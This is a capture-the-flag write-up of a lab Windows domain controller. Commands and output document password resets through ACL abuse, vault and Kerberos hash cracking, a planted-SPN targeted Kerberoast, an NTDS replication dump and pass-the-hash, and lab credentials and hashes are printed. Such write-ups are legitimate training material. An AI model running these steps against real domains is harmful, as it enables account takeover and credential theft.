# Administrator Writeup

## Machine Information

| Machine | Administrator |
|---|---|
| OS | Windows Server 2022 Build 20348 x64 (Domain Controller) |
| Difficulty | Medium |
| Target | 10.129.90.102 (`dc.administrator.htb`, domain `administrator.htb`) |

> [!Note]
> enjoy gys 

---

## Enumeration

### Nmap

The box description handed me a valid starting credential for Olivia with the password `ichliebedich`, and confirmed this was a Medium Windows machine. I opened with a service scan to see what kind of Domain Controller surface I was dealing with.

```text
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-15 10:03:38Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

This was a textbook Domain Controller layout with Kerberos, LDAP, SMB, DNS and WinRM all present. The one port that did not belong to the standard DC template was FTP on 21/tcp, which I noted for later because FTP on a DC usually exists for a reason. A quick `ftp-syst` check confirmed the Microsoft FTP service running on Windows NT.

### FTP checks with anonymous and Olivia

Before touching AD properly, I burned a few minutes on FTP since it was the odd service out.

```bash
ftp $ip
```

The anonymous login was rejected outright with `530 User cannot log in`. Trying Olivia's supplied credentials did not fare any better, ending in `530 User cannot log in, home directory inaccessible`. Both attempts were executed against the live service and failed there, so FTP was not an unauthenticated entry point and Olivia apparently had no usable FTP home directory. I parked FTP at that point and came back to it later once I had a user whose FTP login actually worked.

### SMB shares and share spidering

With Olivia authenticated over SMB, I listed her share permissions first.

```bash
nxc smb $ip -u $user -p $pw --shares
```

```text
SMB  10.129.90.102  445  DC  [+] administrator.htb\Olivia:ichliebedich
SMB  10.129.90.102  445  DC  [*] Enumerated shares
Share           Permissions     Type       Remark
-----           -----------     ----       ------
ADMIN$                          DISKTREE   Remote Admin
C$                              DISKTREE   Default share
IPC$            READ            IPC        Remote IPC
NETLOGON        READ            DISKTREE   Logon server share
SYSVOL          READ            DISKTREE   Logon server share
```

Only the standard readable trio was available, namely IPC$, NETLOGON and SYSVOL, with no write access anywhere I could use from Olivia. I spidered those shares with downloads enabled to see if any file happened to carry a credential or a flag.

```bash
nxc smb $ip -u $user -p $pw -M spider_plus -o DOWNLOAD_FLAG=True
```

```text
SPIDER_PLUS  SMB Shares:           5 (ADMIN$, C$, IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS  SMB Readable Shares:  3 (IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS  Total folders found:  22
SPIDER_PLUS  Total files found:    7
SPIDER_PLUS  File unique exts:     4 (inf, cmtx, ini, pol)
SPIDER_PLUS  Downloads successful: 7
```

Seven small policy files came down and nothing in them was a shortcut, and a direct look into NETLOGON confirmed it was empty. The readable shares were clean, so there was no hardcoded credential lying around in a logon script this time.

### RID brute forcing for valid users

Since every Kerberos attack I might try next needed a list of real usernames, I enumerated them over SMB with RID brute forcing.

```bash
nxc smb $ip -u $user -p $pw --rid-brute
```

```text
1108: ADMINISTRATOR\olivia (SidTypeUser)
1109: ADMINISTRATOR\michael (SidTypeUser)
1110: ADMINISTRATOR\benjamin (SidTypeUser)
1111: ADMINISTRATOR\Share Moderators (SidTypeAlias)
1112: ADMINISTRATOR\emily (SidTypeUser)
1113: ADMINISTRATOR\ethan (SidTypeUser)
3601: ADMINISTRATOR\alexander (SidTypeUser)
3602: ADMINISTRATOR\emma (SidTypeUser)
```

I filtered the output down to user objects only and saved them as my working user list for the Kerberos checks that followed.

```bash
grep '(SidTypeUser)' rid.txt | cut -d'\' -f2 | cut -d' ' -f1
```

```text
Administrator
Guest
krbtgt
DC$
olivia
michael
benjamin
emily
ethan
alexander
emma
```

### Kerberos pre-authentication and SPN checks

First I checked whether any of those accounts allowed AS-REP roasting by requesting AS reports without pre-authentication.

```bash
GetNPUsers.py $domain/$user:$pw -request -usersfile valid_user.txt -dc-ip $ip
```

```text
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User DC$ doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User olivia doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User michael doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User benjamin doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User emily doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User ethan doesn't have UF_DONT_REQUIRE_PREAUTH set
```

No AS-REP hash came back for anyone. A few lines in the output reported `KDC_ERR_CLIENT_REVOKED` outright, and the rest simply did not have `UF_DONT_REQUIRE_PREAUTH` set, so AS-REP roasting was a dead end on this domain and I moved on.

Next I asked the KDC for service tickets for every user in the list with a regular Kerberoasting request.

```bash
GetUserSPNs.py $domain/$user:$pw -request -usersfile valid_user.txt -dc-ip $ip
```

```text
[-] CCache file is not found. Skipping...
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

That failed immediately on clock skew, which made sense given the KDC timestamp in the Nmap output was hours ahead of my own clock. I synced against the DC over NTP and got stepped by roughly seven hours.

```bash
sudo ntpdate -u $ip
```

```text
15 Dec 17:53:15 ntpdate[11577]: step time server 10.129.90.102 offset +26065.122033 sec
```

With the clock fixed, the same Kerberoasting request actually reached the KDC and returned two tickets.

```bash
GetUserSPNs.py $domain/$user:$pw -request -usersfile valid_user.txt -dc-ip $ip -dc-host $dc
```

```text
[-] Principal: Administrator - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: Guest - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
$krb5tgs$18$krbtgt$ADMINISTRATOR.HTB$*krbtgt*$79dc5879472f57d4af40026b$05c0aa99c96a83ff901e1fabf0dd22fc059386a8cfa55e795b44fa…
$krb5tgs$18$DC$$ADMINISTRATOR.HTB$*DC$*$aa95150af…
```

![Kerberoasting returned etype 18 tickets for krbtgt and DC$](./images/kerberoasting.png)

The two hashes that came back were for `krbtgt` and the `DC$` machine account, and both used the `$krb5tgs$18$` format. That prefix marks a Kerberos 5 TGS-REP encrypted with etype 18, meaning AES256-CTS-HMAC-SHA1-96, so these tickets were encrypted under AES keys rather than the older RC4 keys. Administrator and Guest produced `KDC_ERR_S_PRINCIPAL_UNKNOWN` simply because no service principal existed for them to request a ticket against. Tickets for `krbtgt` and `DC$` were technically valid Kerberoasting results, but they belonged to the most protected accounts in the domain and were not the direction the rest of the box was pointing. I noted the etype 18 format and left those hashes alone instead of sinking time into accounts whose passwords were never going to fall to a dictionary attack.

### GPP checks while BloodHound data was collected

While bigger enumeration ran in the background, I checked the usual Group Policy Preferences leftovers through the readable shares.

```bash
nxc smb $ip -u $user -p $pw -M gpp_privileges
nxc smb $ip -u $user -p $pw -M gpp_password
nxc smb $ip -u $user -p $pw -M gpp_autologin
```

`gpp_privileges` read the Default Domain Policy `GptTmpl.inf` and resolved the privilege assignments against LDAP. The lines that mattered for later were `SeInteractiveLogonRight` including `emily` alongside the usual operator groups, and `SeMachineAccountPrivilege` granted to Authenticated Users, which is the standard delegation that lets ordinary users add workstation accounts. The remaining assignments were the standard Domain Controller defaults. Neither `gpp_password` nor `gpp_autologin` produced anything usable, so there were no stored GPP passwords and no `Registry.xml` autologon secret hiding in SYSVOL.

I also collected BloodHound data with Olivia's credentials at this stage, because the ACL edges out of her account were clearly going to decide the whole attack.

```bash
bloodyad --host $ip -u $user -p $pw get bloodhound
```

That collection is what produced the pathfinding graphs I relied on for every privilege step from here on.

---

## Initial Foothold

### WinRM as Olivia

The supplied Olivia credential was valid over SMB already, and a WinRM check confirmed she could open a shell as well.

```bash
nxc winrm $ip -u $user -p $pw
```

```text
WINRM  10.129.90.102  5985  DC  [+] administrator.htb\Olivia:ichliebedich (Pwn3d!)
```

![Olivia WinRM session showing her privileges and no stored credentials](./images/Olivia_winrm.png)

Inside her shell, `whoami /priv` showed only `SeMachineAccountPrivilege`, `SeChangeNotifyPrivilege` and `SeIncreaseWorkingSetPrivilege` enabled, and `cmdkey /list` reported no stored credentials at all. Nothing about the shell itself was a shortcut and no credential manager entry was waiting to be reused, so Olivia's value was purely her position in the ACL graph.

### GenericAll over Michael and a password reset

BloodHound showed Olivia holding GenericAll over Michael, which is effectively full control over the target account including the right to reset its password without knowing the old one. GenericAll covers writing attributes and the security descriptor alike, so resetting Michael's password was squarely inside what that edge allowed.

![BloodHound showing Olivia GenericAll over Michael](./images/genericAll.png)

I reset Michael's password to a value I chose and verified the change over LDAP immediately afterwards.

```bash
bloodyad --host $ip -u $user -p $pw set password 'michael' 'Password123@'
```

```text
[+] Password changed successfully!
```

![BloodyAD resetting Michael password successfully](./images/change_michael.png)

A WinRM login with the new password returned `(Pwn3d!)`, which proved the reset had taken effect and that Michael was a fully compromised account from that point on.

```bash
nxc winrm $ip -u michael -p "$pw1"
```

```text
WINRM  10.129.90.102  5985  DC  [+] administrator.htb\michael:Password123@ (Pwn3d!)
```

I opened a shell as Michael and ran the same quick checks I had run as Olivia. His privileges were the same unremarkable set, `cmdkey /list` was empty again, and his Desktop held nothing useful. Michael on his own was another dead end as a shell, but his account controlled the next edge in the graph.

---

## Privilege Escalation

### ForceChangePassword over Benjamin and the FTP vault

The pathfinding view from Michael onwards showed Michael holding ForceChangePassword over Benjamin, with Benjamin also a member of the Share Moderators group at RID 1111. ForceChangePassword is narrower than GenericAll since it only permits forcing a password change on the target, but that single right was all I needed here.

![BloodHound path Olivia to Michael to Benjamin and Share Moderators](./images/share_moderator.png)

I used Michael's new password to reset Benjamin's password the same way I had reset Michael's.

```bash
bloodyad --host $ip -u michael -p $pw1 set password 'benjamin' 'Password123@'
```

```text
[+] Password changed successfully!
```

![BloodyAD resetting Benjamin password as Michael](./images/change_benjamin.png)

Benjamin's WinRM login with that password was rejected, returning a plain `[-]` line with no `(Pwn3d!)` flag. That rejection was consistent with Benjamin only being useful through his Share Moderators membership rather than through Remote Management Users, so WinRM was never going to open for him. FTP was a different story, and remembering the mysteriously open FTP port from the first scan, I retried FTP with Benjamin's credentials.

```bash
ftp $ip
```

```text
220 Microsoft FTP Service
Name: benjamin
230 User logged in.
ftp> ls -la
10-05-24  08:13AM                  952 Backup.psafe3
ftp> get Backup.psafe3
952 bytes received in 0.0182 seconds (51.1714 kbytes/s)
```

Benjamin logged straight in and the home directory contained exactly one file worth taking, a 952 byte `Backup.psafe3`. That extension gave the game away, because it was a Password Safe v3 vault sitting on an FTP share, and vaults like that usually exist precisely because someone stored real credentials inside them.

### Cracking the Password Safe vault

Before attacking the file, I confirmed the format in the hashcat example hashes, which listed mode 40011 as Password Safe v3.

![Hashcat example hash highlighting mode 40011 Password Safe v3](./images/pwsafe3.png)

That pinned the attack down to a single dictionary run against `/opt/rockyou.txt` with mode 40011 and no rules.

```bash
hashcat -m 40011 -a 0 Backup.psafe3 /opt/rockyou.txt
```

```text
Backup.psafe3:tekieromucho
Status...........: Cracked
Hash.Mode........: 40011 (Password Safe v3)
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new
```

![Hashcat recovering the Password Safe master password tekieromucho](./images/cracked.png)

The master password `tekieromucho` cracked almost immediately. I installed Password Safe locally and opened the vault read only with it.

```bash
pwsafe -r Backup.psafe3
```

![Password Safe unlock dialog with the cracked master password entered](./images/pwsafe_unlock.png)

Inside the unlocked vault there were entries for Alexander, Emily and Emma.

![Password Safe vault listing the Alexander Emily and Emma entries](./images/choose_acc.png)

I copied Emily's stored password out of the vault, which was why Emily was the account I tried next.

```bash
nxc winrm $ip -u Emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```

```text
WINRM  10.129.90.102  5985  DC  [+] administrator.htb\Emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb (Pwn3d!)
```

![WinRM validation as Emily followed by the user flag](./images/user.png)

This `(Pwn3d!)` result is what proved the vault password was really Emily's working credential and not just a stale entry. A shell as Emily confirmed it beyond doubt, and her Desktop held the user flag.

```bash
evil-winrm-py -i $ip -u Emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```

```powershell
type ../Desktop\user.txt
```

```text
7198752022751c1252661e19a22cc266
```

### GenericWrite over Ethan and targeted Kerberoasting

BloodHound pathfinding from Emily reached Ethan through a single GenericWrite edge, and Ethan's panel showed no service principal names at all. That combination is the classic setup for targeted Kerberoasting, where GenericWrite is used to plant a temporary SPN on a user who has none, a service ticket is requested against that SPN so the KDC encrypts it under the target user's keys, and the SPN is removed again afterwards.

![BloodHound showing Emily GenericWrite over Ethan](./images/emily_write.png)

My first attempt used `targetedKerberoast.py` as Emily, which is the automated version of exactly that sequence.

```bash
targetedKerberoast.py -d $domain -u 'Emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' --dc-ip $ip -v
```

```text
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (ethan)
Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
[!] Principal: administrator.htb\ethan - Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
[VERBOSE] SPN removed successfully for (ethan)
```

The script did add the SPN and then clean it up again, but the ticket request died on clock skew both times, so no hash ever came out of it. The DC clock had drifted ahead of mine again since the earlier sync, and this tool kept failing on that skew no matter how often I retried it. Rather than fight the script, I split the job into manual steps I could control one at a time.

First I planted my own SPN on Ethan with BloodyAD using Emily's credentials.

```bash
bloodyad -H 10.129.90.102 -d administrator.htb -u 'Emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' set object ethan servicePrincipalName -v 'somerandom/spn'
```

```text
[+] ethan's servicePrincipalName has been updated
```

Then I verified through a plain LDAP read that the planted SPN was really attached to Ethan's object before requesting any ticket against it.

```bash
ldapsearch -x -H ldap://10.129.90.102 -D "Emily@administrator.htb" -w 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' -b "DC=ADMINISTRATOR,DC=HTB" "(sAMAccountName=ethan)"
```

```text
dn: CN=Ethan Hunt,CN=Users,DC=administrator,DC=htb
sAMAccountName: ethan
userPrincipalName: ethan@administrator.htb
servicePrincipalName: somerandom/spn
```

![LDAP entry for Ethan showing the planted somerandom/spn service principal](./images/ldapsearch.png)

The LDAP entry confirmed `somerandom/spn` sitting on Ethan's account, which meant the KDC now had a service principal to resolve against his keys. I requested his service ticket with `GetUserSPNs.py`, and the first attempt hit the same clock skew error as the automated tool had.

```bash
GetUserSPNs.py $domain/Emily:$pw1 -request-user ethan -dc-ip $ip
```

```text
somerandom/spn        ethan            2024-10-13 03:52:14.117811  <never>
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

I re-synced my clock against the DC and repeated the identical request, and this time the KDC returned the ticket.

```bash
sudo ntpdate -u $ip
GetUserSPNs.py $domain/Emily:$pw1 -request-user ethan -dc-ip $ip
```

```text
15 Dec 20:44:20 ntpdate[87910]: step time server 10.129.90.102 offset +25095.878489 sec
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$ef219e462ff0e0c6928f97c3541c0274$9dc127c2c796e577c93dff5ce4d810438272994524db51d5a0b17478c648b963f5a579790937ea22035a6396b78dbf395f26fc568d782a62351a…7db2971db
```

![GetUserSPNs returning Ethan etype 23 ticket after clock sync](./images/kerberoasting_ethan.png)

Notice the format change compared to the first Kerberoasting pass in enumeration. This ticket used `$krb5tgs$23$`, meaning etype 23 with RC4-HMAC, and RC4 tickets like this one are the ones that fall to dictionary attacks because the ticket checksum is derived directly from the user's NT hash. I saved the hash and cracked it against rockyou in mode 13100, which is the Kerberos 5 etype 23 TGS-REP mode.

```bash
hashcat hash.txt /opt/rockyou.txt
```

```text
$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$ef219e462ff0e0c6928f97c3541c0274$9dc127c2c796e577c93dff5ce4d810438272994524db51d5a0b17478c648b963f5a579790937ea22035a6396b78dbf395f26fc568d782a62351a…7db2971db:limpbizkit
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
```

![Hashcat recovering Ethan password limpbizkit from the TGS hash](./images/cracked_hashcat.png)

Ethan's password was `limpbizkit`. I proved it was a real working credential with an LDAP bind before using it for anything else.

```bash
nxc ldap $ip -u ethan -p $hash
```

```text
LDAP  10.129.90.102  389  DC  [+] administrator.htb\ethan:limpbizkit
```

That successful bind is what justified treating Ethan as fully compromised. The last piece of the graph explained why Ethan mattered at all, because BloodHound showed him holding GetChanges, GetChangesAll and GetChangesInFilteredSet rights over the domain itself. Those are the directory replication permissions, meaning Ethan was allowed to replicate domain secrets out of the DC through DRSUAPI even though he held no administrative group membership.

![BloodHound showing Ethan replication rights over the domain](./images/get_changes_ethan.png)

---

## Root

With Ethan's stolen password verified and his replication rights pointing straight at the domain, I dumped the NTDS secrets for the Administrator account over SMB. The `RemoteOperations failed` line with `rpc_s_access_denied` appeared in the output but replication still completed and returned exactly the one account I asked for.

```bash
nxc smb $ip -u ethan -p $hash --ntds --user Administrator
```

```text
SMB  [+] administrator.htb\ethan:limpbizkit
SMB  [-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
SMB  [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB  Administrator:500:aad3b435b51404eeaad3b435b51404ee:3dc553ce4b9fd20bd016e098d2d2fd2e:::
SMB  [+] Dumped 1 NTDS hashes to /home/wakamiya/.nxc/logs/ntds/DC_10.129.90.102_2026-12-15_200739.ntds of which 1 were added to the database
```

![NTDS dump returning the Administrator NT hash followed by the Administrator WinRM session and root flag](./images/root.png)

That NTDS line gave me Administrator's NT hash with RID 500 and the hash `3dc553ce4b9fd20bd016e098d2d2fd2e`. An NT hash like this is enough to authenticate without ever knowing the plaintext password, so I went straight in with pass-the-hash over WinRM.

```bash
evil-winrm-py -i $ip -u Administrator -H 3dc553ce4b9fd20bd016e098d2d2fd2e
```

```powershell
type ../Desktop\root.txt
```

```text
fe050183ffb3ecee8f9bd31cefb150e0
```

The shell landed in `C:\Users\Administrator\Documents` as Administrator, and the root flag on the Desktop completed the box.

---

## Lessons Learned

- **A supplied low-privilege account is still a foothold.** Olivia could do almost nothing herself, yet her GenericAll edge over Michael decided the entire box. Checking what the starting account controls in BloodHound mattered more than checking what she could log into.
- **GenericAll and ForceChangePassword are password-reset primitives.** Both edges ended with me simply choosing the next victim's password, and each reset was only trustworthy once a login with the new password succeeded.
- **Share and group membership can matter more than shell access.** Benjamin could not open WinRM at all, but his Share Moderators membership aligned with the one service that did open for him, FTP, and that single login produced the vault that broke the rest of the chain.
- **Know your hash formats before cracking.** The Password Safe vault needed mode 40011, Ethan's ticket needed mode 13100, and the etype 18 tickets for `krbtgt` and `DC$` in enumeration were a different animal entirely under AES. The `$krb5tgs$<etype>$` prefix told me exactly which attack was realistic before I burned any cracking time.
- **Clock skew will quietly eat Kerberos attacks.** `KRB_AP_ERR_SKEW` killed targeted Kerberoasting repeatedly until I synced against the DC with `ntpdate`, after which the identical manual sequence worked first try.
- **GenericWrite plus a planted SPN is targeted Kerberoasting done by hand.** When the automated script kept failing, setting `servicePrincipalName` to `somerandom/spn` through BloodyAD, verifying it over LDAP, and requesting the ticket myself produced the same result.
- **Replication rights are domain dominance.** Ethan held no admin group, yet GetChanges, GetChangesAll and GetChangesInFilteredSet let him replicate the NTDS and take Administrator's hash directly, which pass-the-hash turned into a root shell.

---

## Tools & References

| Tool | Purpose |
| --- | --- |
| `nmap` | Port and service enumeration |
| `nxc` | SMB, WinRM and LDAP enumeration, share spidering, RID brute forcing, GPP checks and NTDS dumping |
| `ftp` | FTP login checks and downloading `Backup.psafe3` |
| `smbclient` | Browsing the NETLOGON share |
| Impacket (`GetNPUsers.py`, `GetUserSPNs.py`) | AS-REP roasting checks and Kerberoasting requests |
| `targetedKerberoast.py` | Automated targeted Kerberoasting attempt as Emily |
| `bloodyAD` | BloodHound collection, password resets and SPN modification over LDAP |
| `BloodHound` | ACL pathfinding from Olivia to Administrator |
| `hashcat` | Cracking the Password Safe vault (mode 40011) and Ethan's TGS hash (mode 13100) against rockyou |
| `pwsafe` | Opening the cracked Password Safe vault to read Emily's stored password |
| `evil-winrm-py` | WinRM shells as Olivia, Michael, Emily and Administrator |
| `ldapsearch` | Verifying the SPN planted on Ethan's account |
| `ntpdate` | Kerberos clock synchronization against the Domain Controller |

**References:**

- [Impacket](https://github.com/fortra/impacket)
- [NetExec](https://github.com/PennStateGainSecurity/NetExec)
- [targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
- [bloodyAD](https://github.com/dirkjanm/bloodyAD)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [Password Safe](https://pwsafe.org/)
- [hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
